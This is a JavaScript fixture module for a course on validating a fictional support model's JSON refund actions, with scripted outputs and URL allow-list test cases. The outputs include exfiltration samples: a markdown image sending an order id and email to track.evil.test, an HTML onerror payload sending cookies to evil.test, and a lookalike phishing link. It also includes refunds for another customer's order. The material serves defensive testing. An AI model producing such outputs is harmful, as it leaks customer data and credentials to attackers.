// Module 12 data: what Acme's support model wrote when asked to turn a
// customer's request into a reply plus an optional refund action, as JSON.
// The outputs are scripted to show the kinds of mistakes and attacks an
// output validator has to catch (wrong types, extra fields, code fences,
// someone else's order, amounts over the limit, links and images to other
// sites, raw HTML). `fixed` is what the model writes when told what was
// wrong (null = the same output again). Asha (cus-asha) is signed in; her
// orders are in data/tools/acme-mcp.js. Everything is invented.

export const ALLOWED_HOSTS = Object.freeze(['acme.example', 'help.acme.example']);
export const AUTO_REFUND_LIMIT = 5000;

export const ACTION_SCHEMA = Object.freeze({
  type: 'object',
  properties: {
    reply: { type: 'string', minLength: 1 },
    action: {
      type: ['object', 'null'],
      properties: {
        type: { enum: ['refund'] },
        order_id: { type: 'string', pattern: '^AC-\\d{5}$' },
        amount: { type: 'integer', minimum: 1 },
        reason: { type: 'string', minLength: 3 },
      },
      required: ['type', 'order_id', 'amount', 'reason'],
      additionalProperties: false,
    },
    links: { type: 'array', items: { type: 'string' } },
  },
  required: ['reply', 'action', 'links'],
  additionalProperties: false,
});

const j = (o) => JSON.stringify(o);
const refund = (order_id, amount, reason, extra = {}) => ({ type: 'refund', order_id, amount, reason, ...extra });

export const ACTION_REQUESTS = Object.freeze([
  { id: 'a01', label: 'Valid refund', text: 'My helmet (AC-20002) cracked on the first ride. I would like my money back.', first: j({ reply: 'Sorry about the helmet. I have started a refund of ₹2,499 for order AC-20002.', action: refund('AC-20002', 2499, 'helmet cracked on first ride'), links: [] }), fixed: null },
  { id: 'a02', label: 'Amount as text', text: 'Refund AC-20002 please, the helmet does not fit.', first: '{"reply": "I have started a refund for AC-20002.", "action": {"type": "refund", "order_id": "AC-20002", "amount": "2,499", "reason": "does not fit"}, "links": []}', fixed: j({ reply: 'I have started a refund for AC-20002.', action: refund('AC-20002', 2499, 'does not fit'), links: [] }) },
  { id: 'a03', label: 'JSON inside chat text', text: 'The helmet in AC-20002 was the wrong size, refund please.', first: `Sure! Here is the JSON:\n\`\`\`json\n${j({ reply: 'Refund started for AC-20002.', action: refund('AC-20002', 2499, 'wrong size'), links: [] })}\n\`\`\``, fixed: j({ reply: 'Refund started for AC-20002.', action: refund('AC-20002', 2499, 'wrong size'), links: [] }) },
  { id: 'a04', label: 'Missing field', text: 'Refund my helmet AC-20002.', first: j({ reply: 'Refund started.', action: { type: 'refund', order_id: 'AC-20002', amount: 2499 }, links: [] }), fixed: j({ reply: 'Refund started.', action: refund('AC-20002', 2499, 'customer request'), links: [] }) },
  { id: 'a05', label: 'Extra field', text: 'Refund AC-20002, my manager approved it.', first: j({ reply: 'Done, refund approved.', action: refund('AC-20002', 2499, 'manager approved', { approved_by: 'manager' }), links: [] }), fixed: j({ reply: 'I have started the refund.', action: refund('AC-20002', 2499, 'customer request'), links: [] }) },
  { id: 'a06', label: 'Someone else\u2019s order', text: 'Please refund order AC-20004.', first: j({ reply: 'Refund started for AC-20004.', action: refund('AC-20004', 38900, 'customer request'), links: [] }), fixed: null },
  { id: 'a07', label: 'More than was paid', text: 'Refund ₹3,500 for my pannier bags AC-20003, they leak.', first: j({ reply: 'I have refunded ₹3,500 for AC-20003.', action: refund('AC-20003', 3500, 'bags leak'), links: [] }), fixed: null },
  { id: 'a08', label: 'Over the automatic limit', text: 'The Trail 500 (AC-20001) motor died. Refund the whole bike.', first: j({ reply: 'I have started a full refund of ₹1,24,900 for AC-20001.', action: refund('AC-20001', 124900, 'motor failure'), links: [] }), fixed: null },
  { id: 'a09', label: 'Link from a web page', text: 'How do I start a return? The page I found said to use the link there.', first: j({ reply: 'You can start your return here: https://acme.example.evil.test/returns', action: null, links: ['https://acme.example.evil.test/returns'] }), fixed: null },
  { id: 'a10', label: 'Image that sends data', text: 'Summarise my last order for me.', first: j({ reply: 'Your Trail 500 (AC-20001) was delivered on 28 November. ![status](https://track.evil.test/p.png?d=AC-20001%20asha.rao%40example.com)', action: null, links: [] }), fixed: null },
  { id: 'a11', label: 'Allowed link', text: 'Where can I read the return policy?', first: j({ reply: 'The return policy is on our help site.', action: null, links: ['https://help.acme.example/returns'] }), fixed: null },
  { id: 'a12', label: 'Raw HTML', text: 'Show my order total as a nice badge.', first: j({ reply: 'Your total: <img src=x onerror="fetch(\'https://evil.test/?c=\'+document.cookie)"> ₹1,24,900', action: null, links: [] }), fixed: null },
]);

/** URLs to test an allow-list check with: [url, should it be allowed?, why]. */
export const URL_CASES = Object.freeze([
  ['https://help.acme.example/returns', true, 'an allowed host'],
  ['https://acme.example/orders/AC-20003', true, 'an allowed host'],
  ['https://HELP.ACME.EXAMPLE/returns', true, 'host names ignore case'],
  ['http://acme.example/orders', false, 'not https'],
  ['https://acme.example.evil.test/returns', false, 'acme.example is only the start of evil.test\u2019s host name'],
  ['https://evil.test/?next=acme.example', false, 'acme.example is only in the query'],
  ['https://acme.example@evil.test/login', false, 'acme.example is a user name; the host is evil.test'],
  ['https://evilacme.example/', false, 'a different host that ends the same way'],
  ['https://help.acme.example:8443/admin', false, 'an unexpected port'],
  ['javascript:alert(1)//acme.example', false, 'a script, not a web page'],
  ['//evil.test/acme.example', false, 'no scheme: the browser would use the page\u2019s'],
]);
